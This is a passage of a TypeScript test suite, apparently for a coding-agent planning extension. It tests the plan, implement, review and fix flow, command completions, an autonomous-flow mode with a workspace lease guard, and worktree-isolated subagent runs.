    assert.equal(res.details?.answer, "my custom answer");
    assert.equal(res.details?.wasCustom, true);
  });

  it("blank custom answer from Other is treated as cancelled", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: false });
    const res = await runWithSelect(toolDefs, {
      question: "Q?",
      options: [{ label: "A" }, { label: "B" }],
    }, "Other / type my answer", "   ");
    assert.equal(res.details?.cancelled, true);
    assert.equal(res.details?.answer, null);
  });

  it("allowOther=false omits the Other row from the list", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: false });
    let shownOptions: string[] = [];
    const ctx = fakeCtx({
      hasUI: true,
      mode: "tui",
      ui: {
        ...fakeCtx().ui,
        select: async (_q: string, opts: string[]) => { shownOptions = opts; return null; },
      },
    });
    await toolDefs.ask_user_question.execute("c1", {
      question: "Q?",
      options: [{ label: "A" }, { label: "B" }],
      allowOther: false,
    }, undefined, undefined, ctx);
    assert.deepEqual(shownOptions, ["A", "B"], "no Other row when allowOther=false");
  });

  it("works in normal (non-plan) mode", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: false });
    const res = await runWithSelect(toolDefs, {
      question: "Q?",
      options: [{ label: "A" }, { label: "B" }],
    }, "A");
    assert.equal(res.details?.answer, "A");
  });
});

describe("flow loop regression coverage", () => {
  it("plan-mode re-entry aborts an in-flight flow's review timer (0.13.1)", async () => {
    const state = createFakePi(["read"], { plan: false });
    let reviewSignal: AbortSignal | undefined;
    // Accept the review but never respond — the review stays in flight with
    // its idle timer armed.
    state.onEmit = (event, data) => {
      if (event === "pi-review:run") {
        reviewSignal = data.signal;
        assert.ok(data.accept());
      }
    };

    const flowCwd = createGitRepo("pi-plan-flow-reentry-");
    const planPath = path.join(flowCwd, "plan.md");
    writeFileSync(planPath, "# Plan");

    const ctx = fakeCtx({
      cwd: flowCwd,
      sessionManager: {
        getBranch: () => [
          {
            type: "custom",
            customType: "pi-plan",
            data: {
              enabled: false,
              lastPlanPath: planPath,
              lastPlanTitle: "Some Plan",
              lastPlanStatus: "approved",
              flow: {
                phase: "implement",
                reviewPass: 0,
                baseline: "abc",
                initialDirty: "none",
                initialDirtyPatch: "",
                initialUntrackedSnapshot: "[]",
              },
            },
          },
          {
            type: "message",
            message: {
              role: "assistant",
              content: [{ type: "text", text: "We verified everything. [verification: pass]" }],
            },
          },
        ],
      },
    });

    await state.handlers.session_tree?.[0]({}, ctx);
    const settled = state.handlers.agent_settled?.[0];
    assert.ok(settled);
    const settledDone = settled({}, ctx); // enters review, waits for pi-review
    await new Promise((r) => setTimeout(r, 20));
    assert.ok(reviewSignal, "flow reached the review phase");

    // Re-enter plan mode while the review is in flight.
    await state.commands["plan"].handler("", ctx);

    assert.ok(reviewSignal.aborted, "re-entry aborted the in-flight review");
    await settledDone;
    assert.equal(state.customMessages.length, 0, "discarded flow emits no result");
    const lastEntry = state.entries[state.entries.length - 1];
    assert.equal(lastEntry?.data?.flow, undefined, "flow discarded on re-entry");
    assert.equal(lastEntry?.data?.lastPlanStatus, undefined, "plan status cleared on re-entry");
  });

  it("session_tree branch switch aborts an in-flight review and leaves the restored flow untouched (0.14.4)", async () => {
    const state = createFakePi(["read"], { plan: false });
    let reviewSignal: AbortSignal | undefined;
    // Accept the review but never respond — the review stays in flight with
    // its idle timer armed.
    state.onEmit = (event, data) => {
      if (event === "pi-review:run") {
        reviewSignal = data.signal;
        assert.ok(data.accept());
      }
    };

    const flowCwd = createGitRepo("pi-plan-flow-branch-switch-");
    const planPath = path.join(flowCwd, "plan.md");
    writeFileSync(planPath, "# Plan");

    const branchA = [
      {
        type: "custom",
        customType: "pi-plan",
        data: {
          enabled: false,
          lastPlanPath: planPath,
          lastPlanTitle: "Branch A Plan",
          lastPlanStatus: "approved",
          flow: {
            phase: "implement",
            reviewPass: 0,
            baseline: "abc",
            initialDirty: "none",
            initialDirtyPatch: "",
            initialUntrackedSnapshot: "[]",
          },
        },
      },
      {
        type: "message",
        message: {
          role: "assistant",
          content: [{ type: "text", text: "We verified everything. [verification: pass]" }],
        },
      },
    ];
    // Branch B: a different workflow whose persisted phase is already review.
    const branchB = [
      {
        type: "custom",
        customType: "pi-plan",
        data: {
          enabled: false,
          lastPlanPath: planPath,
          lastPlanTitle: "Branch B Plan",
          lastPlanStatus: "approved",
          flow: {
            phase: "review",
            reviewPass: 1,
            baseline: "def",
            initialDirty: "none",
            initialDirtyPatch: "",
            initialUntrackedSnapshot: "[]",
          },
        },
      },
    ];

    const ctx = fakeCtx({
      cwd: flowCwd,
      sessionManager: {
        getBranch: () => branchA,
      },
    });

    await state.handlers.session_tree?.[0]({}, ctx);
    const settled = state.handlers.agent_settled?.[0];
    assert.ok(settled);
    const settledDone = settled({}, ctx); // branch A enters review, waits for pi-review
    await new Promise((r) => setTimeout(r, 20));
    assert.ok(reviewSignal, "branch A flow reached the review phase");

    // Switch to branch B while branch A's review is in flight.
    (ctx.sessionManager as any).getBranch = () => branchB;
    await state.handlers.session_tree?.[0]({}, ctx);

    assert.ok(reviewSignal!.aborted, "branch switch aborted the in-flight review");
    await settledDone;
    assert.equal(state.customMessages.length, 0, "stale review emits no result");
    const lastEntry = state.entries[state.entries.length - 1];
    assert.equal(lastEntry?.data?.flow?.phase, "review", "restored branch B flow left untouched (not stopped)");
    assert.equal(lastEntry?.data?.lastPlanTitle, "Branch B Plan", "branch B state restored");
  });

  it("stops when verification marker is absent", async () => {
    const state = createFakePi(["read"], { plan: false });
    const ctx = fakeCtx({
      sessionManager: {
        getBranch: () => [
          {
            type: "custom",
            customType: "pi-plan",
            data: {
              enabled: false,
              lastPlanPath: "/some/path.md",
              lastPlanTitle: "Some Plan",
              flow: {
                phase: "implement",
                reviewPass: 0,
                baseline: "abc",
                initialDirty: "none",
                initialDirtyPatch: "",
                initialUntrackedSnapshot: "[]",
              },
            },
          },
          {
            type: "message",
            message: {
              role: "assistant",
              content: [{ type: "text", text: "Done with no marker." }],
            },
          },
        ],
      },
    });

    await state.handlers.session_tree?.[0]({}, ctx);
    const settled = state.handlers.agent_settled?.[0];
    assert.ok(settled);
    await settled({}, ctx);

    const lastEntry = state.entries[state.entries.length - 1];
    assert.equal(lastEntry?.data?.flow?.phase, "stopped", "phase becomes stopped");
  });

  it("completes when verification passes and review has no blocking findings", async () => {
    const state = createFakePi(["read"], { plan: false });
    let reviewEventEmitted = false;
    state.onEmit = (event, data) => {
      if (event === "pi-review:run") {
        reviewEventEmitted = true;
        assert.equal(data.timeout, 3 * 60 * 1000);
        assert.equal(typeof data.onProgress, "function");
        assert.equal(data.gitRange, "abc...HEAD");
        assert.equal(data.requireExactRange, true);
        const accepted = data.accept();
        assert.ok(accepted);
        data.respond({ id: data.id, ok: true, result: { summary: "clean", findings: [] } });
      }
    };

    const flowCwd = createGitRepo("pi-plan-flow-ok-");

    const planPath = path.join(flowCwd, "plan.md");
    writeFileSync(planPath, "# Plan");

    const ctx = fakeCtx({
      cwd: flowCwd,
      sessionManager: {
        getBranch: () => [
          {
            type: "custom",
            customType: "pi-plan",
            data: {
              enabled: false,
              lastPlanPath: planPath,
              lastPlanTitle: "Some Plan",
              flow: {
                phase: "implement",
                reviewPass: 0,
                baseline: "abc",
                initialDirty: "none",
                initialDirtyPatch: "",
                initialUntrackedSnapshot: "[]",
              },
            },
          },
          {
            type: "message",
            message: {
              role: "assistant",
              content: [{ type: "text", text: "We verified everything. [verification: pass]" }],
            },
          },
        ],
      },
    });

    await state.handlers.session_tree?.[0]({}, ctx);
    const settled = state.handlers.agent_settled?.[0];
    assert.ok(settled);
    await settled({}, ctx);

    assert.ok(reviewEventEmitted, "review event was emitted");
    const lastEntry = state.entries[state.entries.length - 1];
    assert.equal(lastEntry?.data?.flow?.phase, "done", "phase becomes done");
    assert.equal(state.customMessages.length, 1);
    assert.equal(state.customMessages[0].message?.customType, "pi-flow-result");
  });

  it("preserves non-blocking findings across a blocking fix pass", async () => {
    const finding = {
      severity: "low",
      file: "index.ts",
      line: 10,
      issue: "test issue",
      evidence: "xxx",
      expectedBehavior: "the issue is gone",
      suggestedFix: "fix it",
      acceptanceCriteria: "the regression check passes",
      blocking: false,
    };
    const blocker = { ...finding, severity: "high", issue: "blocking issue", blocking: true };
    const state = createFakePi(["read"], { plan: false });
    let reviewPass = 0;
    state.onEmit = (event, data) => {
      if (event === "pi-review:run") {
        assert.ok(data.accept());
        data.respond({ id: data.id, ok: true, result: { summary: "reviewed", findings: reviewPass++ === 0 ? [finding, blocker] : [] } });
      }
    };

    const flowCwd = createGitRepo("pi-plan-flow-mixed-");
    const planPath = path.join(flowCwd, "plan.md");
    writeFileSync(planPath, "# Plan");
    const ctx = fakeCtx({
      cwd: flowCwd,
      sessionManager: {
        getBranch: () => [
          {
            type: "custom",
            customType: "pi-plan",
            data: {
              enabled: false,
              lastPlanPath: planPath,
              lastPlanTitle: "Some Plan",
              flow: {
                phase: "implement",
                reviewPass: 0,
                baseline: "abc",
                initialDirty: "none",
                initialDirtyPatch: "",
                initialUntrackedSnapshot: "[]",
              },
            },
          },
          {
            type: "message",
            message: {
              role: "assistant",
              content: [{ type: "text", text: "Checks run. [verification: pass]" }],
            },
          },
        ],
      },
    });

    await state.handlers.session_tree?.[0]({}, ctx);
    const settled = state.handlers.agent_settled?.[0];
    assert.ok(settled);
    await settled({}, ctx);
    let lastEntry = state.entries[state.entries.length - 1];
    assert.equal(lastEntry?.data?.flow?.phase, "fix");
    assert.match(state.sentMessages[0].content, /blocking issue/);
    assert.doesNotMatch(state.sentMessages[0].content, /"issue": "test issue"/);

    await settled({}, ctx);
    lastEntry = state.entries[state.entries.length - 1];
    assert.equal(lastEntry?.data?.flow?.phase, "done");
    assert.deepEqual(lastEntry?.data?.flow?.reviewFindings, [finding]);
    assert.match(state.customMessages[0].message?.content, /1 non-blocking review finding/);
    assert.doesNotMatch(state.customMessages[0].message?.content, /review clean/);
  });

  it("sends valid blocking findings then fails closed on malformed review output", async () => {
    const state = createFakePi(["read"], { plan: false });
    let reviewEventEmitted = false;
    let reviewPass = 0;
    state.onEmit = (event, data) => {
      if (event === "pi-review:run") {
        reviewEventEmitted = true;
        const accepted = data.accept();
        assert.ok(accepted);
        if (reviewPass++ > 0) return data.respond({ id: data.id, ok: true, result: { findings: [] } });
        data.respond({
          id: data.id,
          ok: true,
          result: {
            summary: "blocking issue",
            findings: [
              {
                severity: "high",
                file: "index.ts",
                line: 10,
                issue: "test issue",
                evidence: "xxx",
                expectedBehavior: "the issue is gone",
                suggestedFix: "fix it",
                acceptanceCriteria: "the regression check passes",
                blocking: true,
              },
            ],
          },
        });
      }
    };

    const flowCwd = createGitRepo("pi-plan-flow-fail-");

    const planPath = path.join(flowCwd, "plan.md");
    writeFileSync(planPath, "# Plan");

    const ctx = fakeCtx({
      cwd: flowCwd,
      sessionManager: {
        getBranch: () => [
          {
            type: "custom",
            customType: "pi-plan",
            data: {
              enabled: false,
              lastPlanPath: planPath,
              lastPlanTitle: "Some Plan",
              flow: {
                phase: "implement",
                reviewPass: 0,
                baseline: "abc",
                initialDirty: "none",
                initialDirtyPatch: "",
                initialUntrackedSnapshot: "[]",
              },
            },
          },
          {
            type: "message",
            message: {
              role: "assistant",
              content: [{ type: "text", text: "Checks run. [verification: pass]" }],
            },
          },
        ],
      },
    });

    await state.handlers.session_tree?.[0]({}, ctx);
    const settled = state.handlers.agent_settled?.[0];
    assert.ok(settled);
    await settled({}, ctx);

    assert.ok(reviewEventEmitted, "review event was emitted");
    const lastEntry = state.entries[state.entries.length - 1];
    assert.equal(lastEntry?.data?.flow?.phase, "fix", "phase transitions to fix");
    assert.equal(state.sentMessages.length, 1);
    assert.ok(state.sentMessages[0].content?.includes("Independent review found blocking issues"), "sent fix prompt to user");
    assert.ok(state.sentMessages[0].content?.includes('"expectedBehavior": "the issue is gone"'), "preserves expected behavior");
    assert.ok(state.sentMessages[0].content?.includes('"acceptanceCriteria": "the regression check passes"'), "preserves acceptance criteria");

    await settled({}, ctx);
    const stoppedEntry = state.entries[state.entries.length - 1];
    assert.equal(stoppedEntry?.data?.flow?.phase, "stopped");
    assert.equal(state.customMessages.length, 0, "malformed review never reports clean completion");
  });
});

describe("slash-argument completions", () => {
  it("/plan-fallback set preserves the typed head in completion values", async () => {
    const { commands, handlers } = createFakePi([]);
    const ctx = fakeCtx({
      modelRegistry: {
        getAvailable: () => [
          { provider: "prov", id: "m1", contextWindow: 8_000 },
          { provider: "prov", id: "m2", contextWindow: 8_000 },
        ],
        find: () => undefined,
      },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const cmd = commands["plan-fallback"];
    const first = cmd.getArgumentCompletions("set");
    assert.deepEqual(first.map((i: any) => i.value), ["set", "clear"].filter((v) => v.startsWith("set")));
    const items = cmd.getArgumentCompletions("set ") as Array<{ value: string; label: string }>;
    assert.ok(items.length >= 2);
    for (const item of items) {
      assert.ok(item.value.startsWith("set "), `head preserved: ${item.value}`);
    }
    assert.ok(items.some((i) => i.value === "set prov/m1"));
    const narrowed = cmd.getArgumentCompletions("set prov/m1 ") as Array<{ value: string }>;
    assert.ok(narrowed.every((i) => i.value.startsWith("set prov/m1 ")), "second-chain refs keep first ref in head");
  });

  it("/plan-approve and /goal offer their keyword vocabularies", () => {
    const { commands } = createFakePi([]);
    const approve = commands["plan-approve"].getArgumentCompletions("") as Array<{ value: string }>;
    assert.deepEqual(approve.map((i) => i.value), ["current", "new", "flow"]);
    const goal = commands["goal"].getArgumentCompletions("") as Array<{ value: string }>;
    assert.deepEqual(goal.map((i) => i.value), ["status", "pause", "resume", "clear"]);
    assert.equal(commands["goal"].getArgumentCompletions("fix the bug"), null, "free-text objective → no popup");
  });

  it("/plan-model and /plan-thinking offer their value vocabularies", () => {
    const { commands } = createFakePi([]);
    const model = commands["plan-model"].getArgumentCompletions("") as Array<{ value: string }>;
    assert.deepEqual(model.map((i) => i.value), ["clear"], "no -g anymore; models resolve inline");
    assert.equal(commands["plan-model"].getArgumentCompletions("opencode"), null, "no registry primed -> no model popup");
    const thinking = commands["plan-thinking"].getArgumentCompletions("x") as Array<{ value: string }>;
    assert.deepEqual(thinking.map((i) => i.value), ["xhigh"]);
    const thinkingAll = commands["plan-thinking"].getArgumentCompletions("") as Array<{ value: string }>;
    assert.ok(thinkingAll.some((i) => i.value === "clear") && !thinkingAll.some((i) => i.value === "-g"));
  });
});

describe("autonomous flow (autoFlow) + workspace guard", () => {
  it("agent_settled dispatches /plan-approve flow when autoFlow is on", async () => {
    writePrefs(JSON.stringify({ version: 3, autoFlow: true }));
    const { handlers, toolDefs, sentMessages } = createFakePi(["read"], { plan: true });

    let prefillText = "";
    const ctx = fakeCtx({
      cwd: TMP,
      ui: {
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        setEditorText: (text: string) => { prefillText = text; },
        theme: { fg: (_s: string, t: string) => t },
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Auto", content: "# Auto\nWork." }, undefined, undefined, ctx);
    await handlers.agent_settled?.[0]({}, ctx);

    assert.equal(prefillText, "", "auto mode must not prefill the editor");
    assert.equal(sentMessages.length, 1, "auto mode dispatches the approval command");
    assert.equal(sentMessages[0].content, "/plan-approve flow");
    assert.equal(sentMessages[0].options?.expandPromptTemplates, true, "command routing requires expandPromptTemplates");
  });

  it("auto-start clears a stale /plan-approve prefill before dispatching", async () => {
    writePrefs(JSON.stringify({ version: 3, autoFlow: true }));
    const { handlers, toolDefs, sentMessages } = createFakePi(["read"], { plan: true });

    // Editor still holds the manual prefill (e.g. the user armed auto-flow after
    // the plan was written); a typed command would concatenate onto it.
    let editorText = "/plan-approve";
    const edits: string[] = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: {
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        getEditorText: () => editorText,
        setEditorText: (text: string) => { editorText = text; edits.push(text); },
        theme: { fg: (_s: string, t: string) => t },
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Stale", content: "# Stale\nWork." }, undefined, undefined, ctx);
    await handlers.agent_settled?.[0]({}, ctx);

    assert.deepEqual(edits, [""], "the stale prefill is cleared, and only that write happens");
    assert.equal(editorText, "", "editor is empty after auto-start");
    assert.equal(sentMessages.length, 1, "auto-start still dispatches");
    assert.equal(sentMessages[0].content, "/plan-approve flow");
  });

  it("auto-start leaves unrelated editor content untouched", async () => {
    writePrefs(JSON.stringify({ version: 3, autoFlow: true }));
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });

    let editorText = "half-typed note";
    let getEditorCalls = 0;
    const edits: string[] = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: {
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        getEditorText: () => { getEditorCalls++; return editorText; },
        setEditorText: (text: string) => { editorText = text; edits.push(text); },
        theme: { fg: (_s: string, t: string) => t },
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Keep", content: "# Keep\nWork." }, undefined, undefined, ctx);
    await handlers.agent_settled?.[0]({}, ctx);

    assert.ok(getEditorCalls > 0, "the clear check really inspected the editor (guards against a vacuous test)");
    assert.deepEqual(edits, [], "non-prefill content is never overwritten");
    assert.equal(editorText, "half-typed note");
  });

  it("autoFlow off keeps the human prefill path", async () => {
    writePrefs(JSON.stringify({ version: 3 }));
    const { handlers, toolDefs, sentMessages } = createFakePi(["read"], { plan: true });

    let prefillText = "";
    const ctx = fakeCtx({
      cwd: TMP,
      ui: {
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        setEditorText: (text: string) => { prefillText = text; },
        theme: { fg: (_s: string, t: string) => t },
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Manual", content: "# Manual\nWork." }, undefined, undefined, ctx);
    await handlers.agent_settled?.[0]({}, ctx);

    assert.ok(prefillText.includes("/plan-approve"), "manual mode prefills");
    assert.equal(sentMessages.length, 0, "manual mode sends nothing");
  });

  it("blocks the automatic flow when another live session owns the workspace", async () => {
    writePrefs(JSON.stringify({ version: 3, autoFlow: true }));
    const { handlers, toolDefs, sentMessages, commands } = createFakePi(["read"], { plan: true });

    // Plant a lease owned by a provably-live pid (this test process's parent).
    const agentDir = path.join(TMP, ".pi", "agent");
    const leaseDir = path.join(agentDir, "pi-plan_leases");
    mkdirSync(leaseDir, { recursive: true });
    writeFileSync(path.join(leaseDir, "999999.json"), JSON.stringify({ pid: process.pid, cwd: TMP, startedAt: 1 }));
    // Own pid is excluded by production code; the probe must see it as alive,
    // so patch it to claim any *other* pid is alive too.
    const realKill = process.kill;
    (process as any).kill = (pid: number, signal?: any) => {
      if (signal === 0 && pid === process.pid) return true;
      return realKill.call(process, pid, signal);
    };

    const notices: Array<{ message: string; type?: string }> = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: {
        setStatus: () => {}, setWidget: () => {}, notify: (message: string, type?: string) => notices.push({ message, type }),
        setEditorText: () => {},
        theme: { fg: (_s: string, t: string) => t },
      },
    });

    try {
      await handlers.session_start?.[0]({ reason: "startup" }, ctx);
      // The lease file is keyed 999999 but claims this pid; the guard excludes
      // the process's own pid (`process.pid`), so plant a foreign-looking pid
      // that the patched probe reports alive.
      const foreignPid = process.pid + 100000;
      writeFileSync(path.join(leaseDir, `${foreignPid}.json`), JSON.stringify({ pid: foreignPid, cwd: TMP, startedAt: 1 }));
      (process as any).kill = (pid: number, signal?: any) => {
        if (signal === 0 && pid === foreignPid) return true;
        return realKill.call(process, pid, signal);
      };

      await toolDefs.write_plan.execute("c1", { title: "Guard", content: "# Guard\nWork." }, undefined, undefined, ctx);
      await handlers.agent_settled?.[0]({}, ctx);
      assert.equal(sentMessages.length, 0, "blocked flow must not dispatch the approval command");
      assert.ok(notices.some((n) => n.type === "error" && /blocked/.test(n.message)), "block is reported");

      // warn policy proceeds
      writePrefs(JSON.stringify({ version: 3, autoFlow: true, workspaceGuard: "warn" }));
      await handlers.session_start?.[0]({ reason: "startup" }, ctx);
      await toolDefs.write_plan.execute("c2", { title: "Guard2", content: "# Guard2\nWork." }, undefined, undefined, ctx);
      await handlers.agent_settled?.[0]({}, ctx);
      assert.equal(sentMessages.length, 1, "warn policy proceeds");

      // isolation is the escape hatch from block
      writePrefs(JSON.stringify({ version: 3, autoFlow: true, flowIsolation: "worktree" }));
      await handlers.session_start?.[0]({ reason: "startup" }, ctx);
      await toolDefs.write_plan.execute("c3", { title: "Guard3", content: "# Guard3\nWork." }, undefined, undefined, ctx);
      await handlers.agent_settled?.[0]({}, ctx);
      assert.equal(sentMessages.length, 2, "worktree isolation lets the flow proceed");
    } finally {
      (process as any).kill = realKill;
      rmSync(leaseDir, { recursive: true, force: true });
    }
  });

  it("/plan-auto on starts immediately when a plan is already written", async () => {
    writePrefs(JSON.stringify({ version: 3 }));
    const { commands, handlers, toolDefs, sentMessages } = createFakePi(["read"], { plan: true });
    const notices: string[] = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (m: string) => notices.push(m), theme: { fg: (_s: string, t: string) => t } },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Arm", content: "# Arm\nWork." }, undefined, undefined, ctx);

    await commands["plan-auto"].handler("on", ctx);
    assert.equal(sentMessages.length, 1, "arming with a written plan dispatches approval");
    assert.equal(sentMessages[0].content, "/plan-approve flow");
    assert.ok(notices.some((n) => /started/.test(n)));
  });

  it("bare /plan-auto arms auto-flow AND enters plan mode (practical entry point)", async () => {
    writePrefs(JSON.stringify({ version: 3 }));
    const { commands, handlers, entries } = createFakePi(["read"], { plan: false });
    const notices: string[] = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (m: string) => notices.push(m), theme: { fg: (_s: string, t: string) => t } },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    await commands["plan-auto"].handler("", ctx);

    // armed
    const saved = JSON.parse(readFileSync(prefsPath(), "utf8"));
    assert.equal(saved["pi-plan"].autoFlow, true, "bare /plan-auto arms auto-flow");
    // entered plan mode (persisted state)
    const last = entries.filter((e: any) => e.customType === "pi-plan").at(-1);
    assert.equal(last?.data?.enabled, true, "bare /plan-auto enters plan mode");
    // and says what happens next, without requiring a second command
    assert.ok(notices.some((n) => /Autonomous flow armed/.test(n)), "explains the next step");
  });

  it("/plan-auto on with an already-written plan does not re-enter plan mode", async () => {
    writePrefs(JSON.stringify({ version: 3 }));
    const { commands, handlers, toolDefs, sentMessages } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({
      cwd: TMP,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: () => {}, theme: { fg: (_s: string, t: string) => t } },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Armed", content: "# Armed\nWork." }, undefined, undefined, ctx);
    await commands["plan-auto"].handler("on", ctx);
    assert.equal(sentMessages.length, 1, "existing plan starts immediately");
    assert.equal(sentMessages[0].content, "/plan-approve flow");
  });

  it("/plan-auto on with a written plan clears the prefill before starting", async () => {
    writePrefs(JSON.stringify({ version: 3 }));
    const { commands, handlers, toolDefs, sentMessages } = createFakePi(["read"], { plan: true });

    // Plan already written → the manual prefill sits in the editor.
    let editorText = "/plan-approve";
    const edits: string[] = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: {
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        getEditorText: () => editorText,
        setEditorText: (text: string) => { editorText = text; edits.push(text); },
        theme: { fg: (_s: string, t: string) => t },
      },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Arm", content: "# Arm\nWork." }, undefined, undefined, ctx);

    await commands["plan-auto"].handler("on", ctx);

    assert.deepEqual(edits, [""], "arming clears the stale prefill");
    assert.equal(editorText, "", "editor ends empty");
    assert.equal(sentMessages.length, 1, "and still dispatches the start");
    assert.equal(sentMessages[0].content, "/plan-approve flow");
  });

  it("/plan-auto on leaves unrelated editor content alone", async () => {
    writePrefs(JSON.stringify({ version: 3 }));
    const { commands, handlers, toolDefs } = createFakePi(["read"], { plan: true });
    let editorText = "my own draft";
    const edits: string[] = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: {
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        getEditorText: () => editorText,
        setEditorText: (text: string) => { editorText = text; edits.push(text); },
        theme: { fg: (_s: string, t: string) => t },
      },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Arm", content: "# Arm\nWork." }, undefined, undefined, ctx);

    await commands["plan-auto"].handler("on", ctx);
    assert.deepEqual(edits, [], "unrelated editor content is never overwritten");
    assert.equal(editorText, "my own draft");
  });

  it("/plan-auto persists the toggle and reports status", async () => {
    writePrefs(JSON.stringify({ version: 3 }));
    const { commands, handlers } = createFakePi([]);
    const notices: string[] = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (m: string) => notices.push(m), theme: { fg: (_s: string, t: string) => t } },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    await commands["plan-auto"].handler("status", ctx);
    assert.match(notices.at(-1)!, /auto-flow: off/);
    assert.match(notices.at(-1)!, /guard: block/);
    assert.match(notices.at(-1)!, /isolation: off/);

    await commands["plan-auto"].handler("on", ctx);
    const saved = JSON.parse(readFileSync(prefsPath(), "utf8"));
    assert.equal(saved["pi-plan"].autoFlow, true);

    await commands["plan-auto"].handler("off", ctx);
    const savedOff = JSON.parse(readFileSync(prefsPath(), "utf8"));
    assert.equal(savedOff["pi-plan"].autoFlow, false);
  });

  it("parses the new preference keys and rejects bad values", async () => {
    writePrefs(JSON.stringify({ version: 3, autoFlow: true, workspaceGuard: "warn", flowIsolation: "worktree" }));
    const { commands, handlers } = createFakePi([]);
    const notices: string[] = [];
    const ctx = fakeCtx({
      cwd: TMP,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (m: string) => notices.push(m), theme: { fg: (_s: string, t: string) => t } },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await commands["plan-auto"].handler("status", ctx);
    assert.match(notices.at(-1)!, /auto-flow: on/);
    assert.match(notices.at(-1)!, /guard: warn/);
    assert.match(notices.at(-1)!, /isolation: worktree/);

    writePrefs(JSON.stringify({ version: 3, autoFlow: "yes", workspaceGuard: "nuke", flowIsolation: "maybe" }));
    const failCtx = fakeCtx({
      cwd: TMP,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (m: string) => notices.push(m), theme: { fg: (_s: string, t: string) => t } },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, failCtx);
    await commands["plan-auto"].handler("status", failCtx);
    assert.match(notices.at(-1)!, /auto-flow: off/, "non-boolean autoFlow rejected");
    assert.match(notices.at(-1)!, /guard: block/, "unknown guard policy falls back to block");
    assert.match(notices.at(-1)!, /isolation: off/, "unknown isolation falls back to off");
  });

  it("flow status reports execution mode and auto flag", async () => {
    writePrefs(JSON.stringify({ version: 3, autoFlow: true }));
    const state = createFakePi([]);
    const notices: string[] = [];
    const flowCwd = createGitRepo("pi-plan-status-");
    const planPath = path.join(flowCwd, "plan.md");
    writeFileSync(planPath, "# Plan");
    const ctx = fakeCtx({
      cwd: flowCwd,
      sessionManager: {
        getBranch: () => [{
          type: "custom",
          customType: "pi-plan",
          data: {
            enabled: false,
            lastPlanPath: planPath,
            lastPlanStatus: "approved",
            flow: { phase: "review", reviewPass: 1, execution: "worktree", baseline: "abc", initialDirty: "", initialUntrackedSnapshot: "[]" },
          },
        }],
      },
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (m: string) => notices.push(m), theme: { fg: (_s: string, t: string) => t } },
    });
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await state.commands["flow"].handler("status", ctx);
    assert.match(notices.at(-1)!, /worktree/);
    assert.match(notices.at(-1)!, /auto/);
  });
});

describe("worktree-isolated flow execution (pi-plan.flowIsolation)", () => {
  it("dispatches implement to a worktree-sandboxed subagent and advances to review", async () => {
    writePrefs(JSON.stringify({ version: 3, flowIsolation: "worktree" }));
    const state = createFakePi(["read"], { plan: true });
    let isolationRequest: any;
    let reviewEvent: any;
    state.onEmit = (event, data) => {
      if (event === "pi-subagent:run") {
        isolationRequest = data;
        assert.ok(data.accept(), "isolation dispatch accepted");
        data.respond({
          id: data.id,
          ok: true,
          result: {
            mergeStatus: "applied",
            messages: [{ role: "assistant", content: [{ type: "text", text: "Done. [verification: pass]" }] }],
          },
        });
      }
      if (event === "pi-review:run") {
        reviewEvent = data;
        assert.ok(data.accept());
        data.respond({ id: data.id, ok: true, result: { summary: "clean", findings: [] } });
      }
    };

    const flowCwd = createGitRepo("pi-plan-iso-");
    const ctx = fakeCtx({ hasUI: true, cwd: flowCwd });
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await state.toolDefs.write_plan.execute("c1", { title: "Iso", content: "# Iso\nWork." }, undefined, undefined, ctx);
    await state.commands["plan-approve"].handler("flow", ctx);

    assert.ok(isolationRequest, "implement dispatched to pi-subagent");
    assert.equal(isolationRequest.sandbox, "worktree");
    assert.equal(isolationRequest.merge, "3way");
    assert.equal(isolationRequest.agent, "worker");
    assert.match(isolationRequest.task, /\[verification: pass\]/, "marker contract travels with the task");

    assert.ok(reviewEvent, "review runs after a successful merge");
    const last = state.entries.at(-1);
    assert.equal(last?.data?.flow?.phase, "done");
